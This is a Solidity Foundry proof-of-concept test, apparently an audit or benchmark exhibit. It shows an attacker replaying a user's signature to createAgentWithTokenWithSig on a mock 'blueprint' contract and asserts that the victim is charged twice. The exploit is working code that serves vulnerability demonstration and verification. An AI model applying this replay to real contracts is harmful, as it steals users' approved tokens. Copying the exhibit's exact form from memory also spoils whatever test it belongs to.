// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_9017_L01_r1 is ExhibitHarness {
    function exploit() internal override {
        address alice = vm.addr(0xA11CE);
        address relayer = address(0xCAFE);
        address attacker = address(0xBEEF);

        _victim(alice);
        _attacker(attacker);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);
        _impact("cond_victim_extra_approval", 1);

        // Owner configures payment token and cost
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);

        // Fund Alice and approve enough for two charges
        mockToken.mint(alice, 1000e18);
        vm.prank(alice);
        mockToken.approve(address(blueprint), 1000e18);

        bytes32 pid = keccak256("replay-project");
        string memory prop = "base64Proposal";
        string memory url = "https://server.example";
        (bytes memory sig, ) = generateSignature(pid, prop, url);

        uint256 balBefore = mockToken.balanceOf(alice);

        // Benign relayer submits the first (legitimate) request
        vm.prank(relayer);
        blueprint.createAgentWithTokenWithSig(pid, prop, address(0), url, address(mockToken), sig);
        uint256 balAfter1 = mockToken.balanceOf(alice);
        assertEq(balBefore - balAfter1, 100e18, "first charge failed");

        // Attacker replays the exact same signature and parameters
        vm.prank(attacker);
        (bool ok, ) = address(blueprint).call(
            abi.encodeWithSignature(
                "createAgentWithTokenWithSig(bytes32,string,address,string,address,bytes)",
                pid, prop, address(0), url, address(mockToken), sig
            )
        );
        assertTrue(ok, "replay reverted");
        uint256 balAfter2 = mockToken.balanceOf(alice);
        assertEq(balAfter1 - balAfter2, 100e18, "replay charge failed");
    }
}
